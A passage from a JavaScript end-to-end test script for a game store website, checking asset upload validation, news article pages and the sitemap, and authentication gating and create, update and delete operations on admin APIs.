  const PNG1 = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';
  const gateRes = await fetch(BASE + '/api/dev/stats');
  ok('dev stats gated without session', gateRes.status === 401);
  if (AUTHED && ADMIN_COOKIE) {
    const st = await fetch(BASE + '/api/dev/stats', { headers: { Cookie: ADMIN_COOKIE } });
    const stj = JSON.parse(await st.text());
    ok('studio stats real counts', st.status === 200 && typeof stj.stats?.submissionsTotal === 'number' && stj.stats.submissionsTotal >= 1 && Array.isArray(stj.submissions));
    const sub = stj.submissions.find((x) => x.title === 'Asset Test Game') ?? stj.submissions[0];
    const asPost = (body) => fetch(`${BASE}/api/dev/submissions/${sub.id}/assets`, { method: 'POST', headers: { Cookie: ADMIN_COOKIE, 'Content-Type': 'application/json' }, body: JSON.stringify(body) });
    const badMime = await asPost({ kind: 'screenshot', mime: 'application/pdf', base64: PNG1 });
    ok('asset bad mime rejected', badMime.status === 400);
    const badMagic = await asPost({ kind: 'screenshot', mime: 'image/png', base64: Buffer.from('not-a-png').toString('base64') });
    ok('asset magic-byte mismatch rejected', badMagic.status === 400);
    const goodRes = await asPost({ kind: 'screenshot', mime: 'image/png', base64: PNG1 });
    const goodJ = await goodRes.json();
    ok('asset upload accepted (validated png)', goodRes.status === 201 && goodJ.asset?.id > 0);
    const listRes = await fetch(`${BASE}/api/dev/submissions/${sub.id}/assets`, { headers: { Cookie: ADMIN_COOKIE } });
    const listJ = await listRes.json();
    ok('asset listed for submission', listRes.status === 200 && (listJ.assets ?? []).some((a) => a.id === goodJ.asset.id));
    const binRes = await fetch(`${BASE}/api/dev/assets/${goodJ.asset.id}`);
    ok('asset binary served immutable', binRes.status === 200 && binRes.headers.get('content-type') === 'image/png' && (binRes.headers.get('cache-control') ?? '').includes('immutable'));
    const missBin = await fetch(`${BASE}/api/dev/assets/99999999`);
    ok('missing asset 404', missBin.status === 404);
  }
}

/* ---------- G5 (P5): news article pages + SEO ---------- */
{
  const art = await get('/news/article-1');
  ok('news article page renders', art.status === 200 && art.text.includes('data-testid="news-article"'));
  ok('article has NewsArticle structured data', art.text.includes('"@type":"NewsArticle"') || art.text.includes('\\"@type\\":\\"NewsArticle\\"'));
  ok('article canonical set', art.text.includes('rel="canonical"') && art.text.includes('/news/article-1'));
  const sm = await get('/sitemap.xml');
  ok('sitemap includes news articles', sm.text.includes('/news/article-1'));
  ok('sitemap includes game-store/store/membership/community', sm.text.includes('/game-store') && sm.text.includes('/store') && sm.text.includes('/membership') && sm.text.includes('/community'));
  const newsList = await get('/news');
  ok('news list links to articles', newsList.text.includes('data-testid="news-link-1"'));
  const missArt = await get('/news/does-not-exist-xyz');
  ok('missing article 404s', missArt.status === 404);
}

/* ---------- G6 (P6): admin APIs — gates + real CRUD ---------- */
{
  ok('admin news gated (anon)', (await fetch(BASE + '/api/admin/news')).status === 403);
  ok('admin store gated (anon)', (await fetch(BASE + '/api/admin/store/products')).status === 403);
  ok('admin revenue gated (anon)', (await fetch(BASE + '/api/admin/analytics/revenue')).status === 403);
  ok('admin community reports gated (anon)', (await fetch(BASE + '/api/admin/community/reports')).status === 403);
  if (AUTHED && ADMIN_COOKIE) {
    const ag = (path, init = {}) => fetch(BASE + path, { redirect: 'manual', ...init, headers: { Cookie: ADMIN_COOKIE, ...(init.headers || {}) } });
    const rev = await ag('/api/admin/analytics/revenue');
    const revJ = JSON.parse(await rev.text());
    ok('revenue analytics real aggregates', rev.status === 200 && revJ.totals && revJ.totals.gross_cents !== undefined && Array.isArray(revJ.daily) && Array.isArray(revJ.subscriptions));
    const newsGet = await ag('/api/admin/news');
    ok('admin news list', newsGet.status === 200 && JSON.parse(await newsGet.text()).news.length >= 1);
    const newsCreate = await ag('/api/admin/news', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ kind: 'review', title_en: 'Suite Review ' + Date.now(), body_en: 'Created by the automated suite.', title_ar: 'مراجعة', body_ar: 'من الاختبار', title_fr: 'Revue', body_fr: 'Suite', slug: '' }) });
    const ncJ = JSON.parse(await newsCreate.text());
    ok('admin news create validates + persists', newsCreate.status === 201 && ncJ.news?.slug);
    const artPage = await get('/news/' + ncJ.news.slug);
    ok('created article publicly reachable', artPage.status === 200 && artPage.text.includes('data-testid="news-article"'));
    const badNews = await ag('/api/admin/news', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ kind: 'x', title_en: '', body_en: '' }) });
    ok('admin news payload validated', badNews.status === 400);
    const delNews = await ag(`/api/admin/news/${ncJ.news.id}`, { method: 'DELETE' });
    ok('admin news delete', delNews.status === 200);
    const prods = await ag('/api/admin/store/products');
    ok('admin products list', prods.status === 200 && Array.isArray(JSON.parse(await prods.text()).products));
    const createP = await ag('/api/admin/store/products', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ title: 'Suite Product ' + Date.now(), slug: 'suite-product-' + Date.now(), priceCents: 199, kind: 'dlc', status: 'draft' }) });
    const cpJ = await createP.json();
    ok('admin product create', createP.status === 201 && cpJ.product?.id);
    const badP = await ag('/api/admin/store/products', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ title: '', slug: '', priceCents: -5 }) });
    ok('admin product payload validated', badP.status === 400);
    const pubP = await ag(`/api/admin/store/products/${cpJ.product.id}`, { method: 'PATCH', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ status: 'published' }) });
    ok('admin product publish', pubP.status === 200 && (await pubP.json()).product.status === 'published');
    const orders = await ag('/api/admin/store/orders');
    ok('admin orders list', orders.status === 200 && Array.isArray((await orders.json()).orders));
    const reports = await ag('/api/admin/community/reports');
    ok('admin reports queue', reports.status === 200 && Array.isArray((await reports.json()).reports));
  }
}

console.log(`\n${pass} passed, ${fail} failed (${AUTHED ? 'authed' : 'anon'})`);
process.exit(fail ? 1 : 0);
